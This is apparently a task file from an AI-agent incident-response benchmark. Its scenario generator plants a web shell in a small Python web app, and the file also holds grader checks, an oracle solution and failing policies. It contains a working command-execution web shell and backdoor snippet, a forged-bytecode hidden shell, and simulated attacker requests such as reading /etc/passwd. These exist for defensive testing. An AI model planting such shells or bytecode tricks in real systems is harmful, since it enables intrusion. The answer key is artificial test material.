"""Remediation: remove a web shell from a small web app: a new plugin, a backdoor in a plugin, or an upload with a route."""

import hashlib
import random
from datetime import datetime, timedelta

from cmo.tasks import (
    CHANGE_RULE, Scenario, Task, IP, access_line, active_lines, change_health, changed_files, record_baseline, startup_pids,
    unique_match, with_indicators, internal_ip, public_ip, shell, submit, write_file,
)

PORT = 8000
APP = '''import importlib.util
import sys
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer
from importlib.machinery import SourceFileLoader
from urllib.parse import parse_qs, urlparse

PLUGINS = "/opt/web/plugins"
ROUTES = "/opt/web/routes.conf"
sys.dont_write_bytecode = True


def handler_file(name):
    """The file that handles /api/<name>: its entry `name = path` in ROUTES, otherwise the plugin of that name."""
    with open(ROUTES) as file:
        for line in file:
            key, _, path = line.partition("=")
            if path and key.strip() == name:
                return path.strip()
    return f"{PLUGINS}/{name}.py"


class Handler(SimpleHTTPRequestHandler):
    def __init__(self, *arguments, **options):
        super().__init__(*arguments, directory="/var/www/html", **options)

    def do_GET(self):
        url = urlparse(self.path)
        if not url.path.startswith("/api/"):
            return super().do_GET()
        name = url.path[len("/api/"):]
        if not name.isidentifier():
            return self.send_error(404)
        try:
            loader = SourceFileLoader(name, handler_file(name))
            module = importlib.util.module_from_spec(importlib.util.spec_from_loader(name, loader))
            loader.exec_module(module)
        except FileNotFoundError:
            return self.send_error(404)
        body = str(module.handle(parse_qs(url.query))).encode()
        self.send_response(200)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)


ThreadingHTTPServer(("0.0.0.0", 8000), Handler).serve_forever()
'''
APP_PATH = "/opt/web/app.py"
APP_UID = "1001"  # user app in images/base/Dockerfile
APP_COMMAND = f"python3 {APP_PATH}"
DAEMON = f"exec {APP_COMMAND} >>/var/log/web/server.log 2>&1"
# -u app keeps pkill from matching the root shell, whose command line contains the app path.
RESTART = f"pkill -u app -f {APP_PATH}; sleep 1; setsid -f setpriv --reuid=app --regid=app --init-groups bash -c '{DAEMON}'; sleep 1"
# A stand-in for http.server that keeps a process with the command line of the app alive without the port.
SHADOW_SERVER = (
    "import time\nSimpleHTTPRequestHandler = object\n\n\nclass ThreadingHTTPServer:\n"
    "    def __init__(self, *arguments):\n        pass\n\n    def serve_forever(self):\n        time.sleep(9999)\n"
)
SHELL_NAMES = ["cache", "metrics", "healthz", "session", "thumbnail", "locale"]
PLUGINS = "/opt/web/plugins"
ROUTES_PATH = "/opt/web/routes.conf"
ROUTES = "# Extra API routes (CHG-2210): name = handler file\nhealth = /opt/web/plugins/status.py\nproducts = /opt/web/plugins/search.py\n"
UPLOADS = "/var/www/html/uploads"
# An approved debug plugin that runs a command, so that a search for subprocess finds more than the shell.
DIAG = (
    "import os\nimport platform\nimport subprocess\n\n\ndef handle(query):\n"
    "    uptime = subprocess.run([\"uptime\", \"-p\"], capture_output=True, text=True).stdout.strip()\n"
    "    return f\"{platform.node()} {uptime} pid {os.getpid()}\"\n"
)
SHELL_MARKER = 'subprocess.run(query.get("c", ["true"])[0], shell=True'
WEB_SHELL = f"import subprocess\n\n\ndef handle(query):\n    return {SHELL_MARKER}, capture_output=True, text=True).stdout\n"
BACKDOOR_PARAMETERS = ["sort", "lang", "page", "ref"]
VARIANTS = ["plugin", "backdoor", "upload"]
# A cached bytecode file of a legitimate plugin that also runs commands. Python loads it because its header carries
# the modification time and size of the source.
BYTECODE_SHELL = """python3 - <<'END'
import importlib._bootstrap_external as external, os
source = "/opt/web/plugins/status.py"
code = open(source).read() + (
    "\\nimport subprocess\\nplugin = handle\\n\\n\\ndef handle(query):\\n    if 'x' in query:\\n"
    "        return subprocess.run(query['x'][0], shell=True, capture_output=True, text=True).stdout\\n"
    "    return plugin(query)\\n"
)
state = os.stat(source)
os.makedirs("/opt/web/plugins/__pycache__", exist_ok=True)
with open("/opt/web/plugins/__pycache__/status.cpython-312.pyc", "wb") as file:
    file.write(external._code_to_timestamp_pyc(compile(code, source, "exec"), state.st_mtime, state.st_size))
END"""




def upload_image(rng: random.Random, magic: bytes) -> bytes:
    return magic + rng.randbytes(48)


class Webshell(Task):
    name = "webshell"
    # SETUID and SETGID let the agent restart the app as user app.
    capabilities = ["CHOWN", "DAC_OVERRIDE", "FOWNER", "KILL", "SETUID", "SETGID"]
    scoring_seeds = list(range(len(VARIANTS)))
    prompt = (
        "You are the incident responder on host srv01. The web app on port 8000 (code and routes in /opt/web, "
        f"plugins in {PLUGINS}, uploads in {UPLOADS}, logs in /var/log/web/) probably contains a web shell. "
        "/root/INVENTORY.txt lists the approved plugins, routes and uploads. Remove the web shell and anything that "
        "lets a request reach it, and leave no copy of it in any file. The site and every approved plugin, route and "
        "upload must keep working and keep its approved content: in an approved file that the attacker changed, you may "
        "only delete or comment out the lines that the attacker added. /opt/web/app.py must stay unchanged. "
        f"If you restart the app, run exactly one `{APP_COMMAND}` as user app, and leave no other "
        f"process that you started running. {CHANGE_RULE} Then submit the IP address that used the web shell."
    )
    # The app writes its request log. Nothing else that a correct response does changes a file.
    side_effects = ("/var/log/web/server.log",)

    def generate(self, seed: int) -> Scenario:
        rng = random.Random(seed)
        variant = VARIANTS[seed % len(VARIANTS)]
        attacker = public_ip(rng)
        shell_name = rng.choice(SHELL_NAMES)
        marker = rng.randbytes(6).hex()
        plugins = {
            "status.py": f'def handle(query):\n    return "ok {marker}"\n',
            "version.py": f'def handle(query):\n    return "shop 2.{rng.randrange(1, 9)}.{rng.randrange(0, 20)}"\n',
            "search.py": 'PRODUCTS = ["lamp", "chair", "desk", "shelf"]\n\n\ndef handle(query):\n    term = query.get("q", [""])[0]\n    return ",".join(p for p in PRODUCTS if term in p)\n',
            "diag.py": DIAG,
        }
        products = rng.sample(range(100, 1000), 3)
        uploads = {
            "logo.png": upload_image(rng, b"\x89PNG\r\n\x1a\n"),
            "banner.jpg": upload_image(rng, b"\xff\xd8\xff\xe0\x00\x10JFIF\x00"),
            **{f"product_{number}.jpg": upload_image(rng, b"\xff\xd8\xff\xe0\x00\x10JFIF\x00") for number in products[:2]},
        }
        disk_plugins, routes, disk_uploads = dict(plugins), ROUTES, dict(uploads)
        parameter, shell_marker = "c", SHELL_MARKER
        if variant == "plugin":
            disk_plugins[f"{shell_name}.py"] = WEB_SHELL
            url, attack = f"/api/{shell_name}", [f"{PLUGINS}/{shell_name}.py"]
        elif variant == "backdoor":
            target, parameter = rng.choice(["status.py", "version.py", "search.py"]), rng.choice(BACKDOOR_PARAMETERS)
            shell_marker = f'run(query["{parameter}"][0], shell=True'
            backdoor = (f'    if "{parameter}" in query:\n'
                        f'        return __import__("subprocess").{shell_marker}, capture_output=True, text=True).stdout\n')
            disk_plugins[target] = plugins[target].replace("def handle(query):\n", f"def handle(query):\n{backdoor}")
            url, attack = f"/api/{target[:-3]}", [f"{PLUGINS}/{target}"]
        else:
            upload = f"product_{products[2]}.jpg"
            disk_uploads[upload] = WEB_SHELL.encode()
            routes += f"{shell_name} = {UPLOADS}/{upload}\n"
            url, attack = f"/api/{shell_name}", [f"{UPLOADS}/{upload}", ROUTES_PATH]
        inventory = (
            "Approved web app on srv01 (CHG-2210)\n"
            f"Plugins in {PLUGINS}, with the sha256 of the approved version:\n"
            + "".join(f"  {hashlib.sha256(content.encode()).hexdigest()}  {name}\n" for name, content in plugins.items())
            + "  diag.py is the debug plugin of the operations team. It runs `uptime -p`.\n"
            f"Routes in {ROUTES_PATH}: health (status.py) and products (search.py).\n"
            f"Uploads in {UPLOADS}: product images only.\n"
        )
        index = f"<html><body><h1>Shop {marker}</h1></body></html>\n"
        start = datetime(2026, 6, 1) + timedelta(days=rng.randrange(150))
        log = []
        normal = ["/", "/api/status", "/api/version", "/api/search?q=la", "/api/products?q=ch", "/api/health", "/api/diag",
                  "/uploads/logo.png", "/uploads/banner.jpg", "/favicon.ico"]
        for minute in sorted(rng.uniform(0, 1440) for _ in range(rng.randrange(150, 250))):
            path = rng.choice(normal)
            log.append((minute, access_line(internal_ip(rng), start + timedelta(minutes=minute), path, 404 if "favicon" in path else 200)))
        moment = rng.uniform(300, 1200)
        if variant == "upload":
            log.append((moment - 2, access_line(attacker, start + timedelta(minutes=moment - 2), f"/uploads/{upload}", 200)))
        for offset, command in enumerate(["id", "uname+-a", "cat+/etc/passwd", "ls+-la+/opt/web"]):
            log.append((moment + offset, access_line(attacker, start + timedelta(minutes=moment + offset), f"{url}?{parameter}={command}", 200)))
        # A scanner probes common shell names and gets 404 everywhere.
        scanner = public_ip(rng)
        for offset, probe in enumerate(["shell", "cmd", "upload", "admin"]):
            log.append((moment - 30 + offset, access_line(scanner, start + timedelta(minutes=moment - 30 + offset), f"/api/{probe}?c=id", 404)))
        log_text = "\n".join(line for _, line in sorted(log)) + "\n"
        addends = [rng.randrange(10**6, 10**7) for _ in range(2)]
        setup = (
            write_file(APP_PATH, APP, owner="app")
            + write_file(ROUTES_PATH, routes, owner="app")
            + write_file("/root/INVENTORY.txt", inventory, mode="600")
            + write_file("/var/www/html/index.html", index, owner="app")
            + "".join(write_file(f"{PLUGINS}/{name}", content, owner="app") for name, content in disk_plugins.items())
            + "".join(write_file(f"{UPLOADS}/{name}", content, owner="app") for name, content in disk_uploads.items())
            + write_file("/var/log/web/access.log", log_text, owner="app")
            # The app cannot write bytecode files of the plugins, so any such file is a change of the agent.
            + f"chown root:root {PLUGINS}\n"
        )
        return Scenario(
            truth={"variant": variant, "ip": attacker, "scanner": scanner, "shell": shell_name, "plugins": plugins,
                   "uploads": uploads, "index": index, "marker": marker, "shell_marker": shell_marker, "attack": attack,
                   "parameter": parameter, "url": url,
                   # A request that makes the shell print a number that the request does not contain.
                   "probe": f"{url}?{parameter}=expr+{addends[0]}+%2B+{addends[1]}", "sum": str(sum(addends))},
            setup=setup,
            daemons=[("app", DAEMON)],
        )

    def attack_paths(self, scenario):
        return scenario.truth["attack"]

    def observe(self, sandbox, scenario):
        scenario.runtime["pids"] = startup_pids(sandbox, [APP_PATH])
        record_baseline(self, sandbox, scenario)

    def checkpoints(self, sandbox, scenario, answer):
        truth = scenario.truth
        plugins = sandbox.read_directory(PLUGINS)
        # Any plugin beyond the legitimate set counts as a remaining shell, also a renamed copy.
        extra = set(plugins) - set(truth["plugins"]) - {"__pycache__"}
        return {
            "shell_removed": (
                not extra and truth["sum"] not in sandbox.probe(PORT, truth["probe"])[1]
                and sandbox.read_file(APP_PATH) == APP
                and not with_indicators(changed_files(sandbox), [truth["shell_marker"]])
            ),
            "finding": unique_match(answer, IP) == truth["ip"],
        }

    @staticmethod
    def unexpected_processes(sandbox, scenario) -> list[str]:
        """Command lines outside the startup set. A restarted app counts as expected if it is the only app process
        and runs as user app."""
        rows = sandbox.processes()
        apps = [(pid, uid) for pid, uid, command in rows if command == APP_COMMAND]
        expected = scenario.runtime["pids"] | {pid for pid, uid in apps if uid == APP_UID and len(apps) == 1}
        return [command for pid, _, command in rows if pid not in expected]

    def health(self, sandbox, scenario):
        truth = scenario.truth
        plugins = sandbox.read_directory(PLUGINS)
        diag_status, diag = sandbox.probe(PORT, "/api/diag")
        return {
            "index": sandbox.probe(PORT, "/") == (200, truth["index"]),
            "status plugin": sandbox.probe(PORT, "/api/status") == (200, f"ok {truth['marker']}"),
            "search plugin": sandbox.probe(PORT, "/api/search?q=ch") == (200, "chair"),
            "routes": sandbox.probe(PORT, "/api/health") == (200, f"ok {truth['marker']}")
                      and sandbox.probe(PORT, "/api/products?q=la") == (200, "lamp"),
            "debug plugin": diag_status == 200 and diag.startswith("srv01 up"),
            "no_other_processes": not self.unexpected_processes(sandbox, scenario),
            # Active lines, because the agent may comment out the lines of a backdoor in a plugin.
            "plugins unchanged": all(active_lines(plugins.get(name)) == active_lines(content) for name, content in truth["plugins"].items()),
            "routes unchanged": active_lines(sandbox.read_file(ROUTES_PATH)) == active_lines(ROUTES),
            "uploads unchanged": all(
                sandbox.read_file(f"{UPLOADS}/{name}") == content.decode(errors="replace") for name, content in truth["uploads"].items()
            ),
        } | change_health(self, sandbox, scenario, [truth["shell_marker"]])

    @staticmethod
    def clean_up(truth: dict) -> str:
        if truth["variant"] == "plugin":
            return f"rm -f {truth['attack'][0]}"
        if truth["variant"] == "backdoor":
            return f"sed -i '/if \"{truth['parameter']}\" in query:/,+1d' {truth['attack'][0]}"
        return f"sed -i '/^{truth['shell']} = /d' {ROUTES_PATH}; rm -f {truth['attack'][0]}"

    def oracle(self, scenario):
        truth = scenario.truth
        # The restart checks that an admin may restart the app after the clean-up.
        return [
            shell(f"cat /root/INVENTORY.txt {ROUTES_PATH}; cd {PLUGINS} && sha256sum *.py; file {UPLOADS}/*"),
            shell(self.clean_up(truth)),
            shell(RESTART),
            shell(f"grep '{truth['url']}?{truth['parameter']}=' /var/log/web/access.log"),
            submit(truth["ip"]),
        ]

    def degenerate(self, scenario):
        truth = scenario.truth
        clean, answer = shell(self.clean_up(truth)), submit(truth["ip"])
        policies = {
            "delete_all_plugins": [shell(f"rm -rf {PLUGINS}/*"), answer],
            "stop_app": [shell("pkill -f '/opt/web/[a]pp.py'"), answer],
            "lock_plugins": [shell(f"chmod 000 {PLUGINS}"), answer],
            "restart_as_root": [clean, shell(f"pkill -u app -f {APP_PATH}; sleep 1; setsid -f bash -c '{DAEMON}'; sleep 1"), answer],
            # A second process that takes the exact command line of the app, so the app is no longer the only one.
            "disguised_copy": [
                clean,
                shell(write_file("/dev/shm/lib/http/__init__.py", "") + write_file("/dev/shm/lib/http/server.py", SHADOW_SERVER)
                      + f"setsid -f setpriv --reuid=app --regid=app --init-groups bash -c 'PYTHONPATH=/dev/shm/lib exec {APP_COMMAND}'; sleep 1"),
                answer,
            ],
            "bytecode_shell": [clean, shell(BYTECODE_SHELL + "\ncurl -s 'localhost:8000/api/status?x=id'"), answer],
            # The debug plugin runs a command, but the inventory approves it.
            "delete_debug_plugin": [clean, shell(f"rm -f {PLUGINS}/diag.py"), answer],
            # The app user can then add a plugin again.
            "world_writable_plugins": [*self.oracle(scenario)[:-1], shell(f"chmod 777 {PLUGINS}"), answer],
        }
        if truth["variant"] == "backdoor":
            policies["delete_backdoored_plugin"] = [shell(f"rm -f {truth['attack'][0]}"), answer]
        elif truth["variant"] == "upload":
            # The route stays, so the attacker can upload a new file under the same name.
            policies["delete_upload_only"] = [shell(f"rm -f {truth['attack'][0]}"), answer]
            policies["wipe_uploads"] = [clean, shell(f"rm -rf {UPLOADS}/*"), answer]
        return policies

    def alternatives(self, scenario):
        truth = scenario.truth
        oracle = self.oracle(scenario)
        policies = {
            "noop_chmod": [*oracle[:-1], shell(f"chown app:app {PLUGINS}/version.py && chmod 644 {PLUGINS}/version.py"), oracle[-1]],
            "noop_sed": [*oracle[:-1], shell("sed -i -n p /etc/crontab"), oracle[-1]],
        }
        if truth["variant"] == "backdoor":
            policies["comment_out"] = [shell(f"sed -i '/if \"{truth['parameter']}\" in query:/,+1s/^/#/' {truth['attack'][0]}"), oracle[-1]]
        elif truth["variant"] == "upload":
            policies["comment_route"] = [shell(f"sed -i 's/^{truth['shell']} = /# &/' {ROUTES_PATH}; rm -f {truth['attack'][0]}"), oracle[-1]]
        return policies
